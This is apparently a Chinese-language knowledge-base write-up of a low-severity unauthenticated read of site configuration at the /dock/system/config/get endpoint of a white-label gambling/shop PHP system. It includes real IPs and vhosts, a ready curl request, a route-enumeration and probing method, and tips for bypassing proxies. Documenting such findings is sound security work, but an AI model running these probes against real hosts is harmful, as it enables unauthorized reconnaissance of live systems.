# 白标 PHP 会员侧 /dock 应用 system/config/get 未授权读取站点运营配置

## 适用对象（指纹）

- 白标博彩/商城 PHP 系统：后台 API 前缀 `/control`（vue-antd-admin 风格），会员侧 API 前缀 `/dock`
- 服务端 ThinkPHP 6 + nginx + PHP-FPM；一个 IP 上承载多个白标 vhost（品牌不同、代码同源）
- 响应统一 JSON：`{"errCode":<int>,"errMsg":"...","data"|"dataSet":...}`
- 受保护接口的匿名回包固定为 **36 字节** `{"errCode":-10,"errMsg":"未登陆"}`（「陆」不是「录」，可当指纹）

## 前置条件

- 目标 443 可达；能直连真实 A 记录（本实例 27.124.20.101 / 27.124.20.113，同一套应用）
- **不需要**账号、Cookie、token、Authorization
- 必须钉对 Host/SNI：本实例 vhost 为 `0903.yncp123.cc`（同机还有 `api.orientalshopping.cc`，docroot `/www/wwwroot/api.orientalshopping.cc`）
- 建议绕开本机 TUN/代理，用 raw TLS 或 `--resolve` + `--noproxy '*'`

## 复现请求

```
GET /dock/system/config/get HTTP/1.1
Host: <VHOST>
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: */*
Connection: close
```

一条命令版：

```bash
curl -k -sS --noproxy '*' -H 'Accept: */*' \
  --resolve 0903.yncp123.cc:443:27.124.20.101 \
  'https://0903.yncp123.cc/dock/system/config/get'
```

预期 `HTTP/1.1 200 OK`、`Content-Type: application/json`、约 433B：

```json
{"errCode":0,"errMsg":"ok","data":{
  "webTitle":"...",
  "banner1": "/image/....png",
  "onlineService":"https://<第三方客服平台>/...",
  "withdrawalCount":"...",
  "withdrawalMoney":"...",
  "...":"..."
}}
```

字段：`webTitle` 站点标题、`banner*` 首页轮播图、`onlineService` 在线客服接入地址（可作同运营方横向线索）、`withdrawalCount`/`withdrawalMoney` 提现次数与金额阈值等运营参数。

## 判据

| 现象 | 结论 |
|---|---|
| 200 + `errCode:0` + 非空 data，无任何凭据 | 未授权成立 |
| 200 + 36B `{"errCode":-10,"errMsg":"未登陆"}` | 受保护，判否 |
| 200 但 data 空/null | 接口放行但无数据，不足以定级为泄露 |
| 404 / nginx 默认页 | Host/SNI 未钉对，或该部署无此路由 |

## 只读性证明（必做，决定定级）

```
GET /dock/system/config/set HTTP/1.1
Host: <VHOST>
Connection: close
```

本实例返回 `404 Not Found`（nginx 548B 默认页）⇒ 同命名空间下不存在配置写动作，泄露面仅限读取。
**不要**对 `/dock` 下的 add/update/delete/save 类路由做盲写验证；用不存在的 id 或空参数确认「接口存在但无副作用」即可。

## 命名空间普查姿势（同类站群复用）

1. 抓会员侧 SPA 或其主 bundle，`grep -o '/dock/[a-zA-Z0-9_/-]*'` 去重得到全量候选路由（本实例枚举了 92 条）。
2. 逐条零凭证 GET，间隔 ≥1.5s，按三分类落表：
   - 200 且 `errCode:0` + data 非空 → 未授权候选；
   - 36B `未登陆` → 受保护（正常）；
   - 404 → 路由不存在。
3. 优先跑只读语义：`config/get`、`index`、`list`、`get*`；system 命名空间往往是白名单重灾区。
4. 命中后做两条负控：受保护路由回 36B、外部 TEST-NET 地址超时 0B，排除「整站无鉴权」与「代理假响应」。

## 常见失败原因

1. **裸 IP / 默认 SNI**：落到默认站或 nginx 404，必须 `--resolve` 钉真实 vhost。
2. **本机 TUN/代理假响应**：先打 `192.0.2.123:443` 应超时 0B；或 raw socket 绑物理网卡（`IP_UNICAST_IF` + `bind`）。
3. **该部署已补鉴权**：接口回 `errCode:-10` 或 401，换同族其它 vhost/实例再试。
4. **看到 `Set-Cookie: PHPSESSID` 就以为要登录**：PHP 默认 session_start 无条件下发，与鉴权无关，判据看 body 的 errCode。

## 影响与定级

- 泄露：站点运营配置（标题、banner 路径、在线客服地址、提现阈值等），不含用户/订单 PII、不含密钥。
- 无写入、无越权读取（config/set 为 404）。
- 定级 **low**；实用价值：确认白标系统族与运营方身份、拿运营参数、客服平台作为同团伙横向测绘入口，并作为 `/dock` 命名空间进一步枚举的入口证据。

## 关联

- 同族后台侧（`/control` 前缀）的同名接口未授权：知识库条目 677（不同 vhost/品牌，同一套代码形态）。
- 同族会员侧 `/dock/member/member/updateUser` 批量赋值：知识库条目 690（需会员 token，与本条的匿名只读面互补）。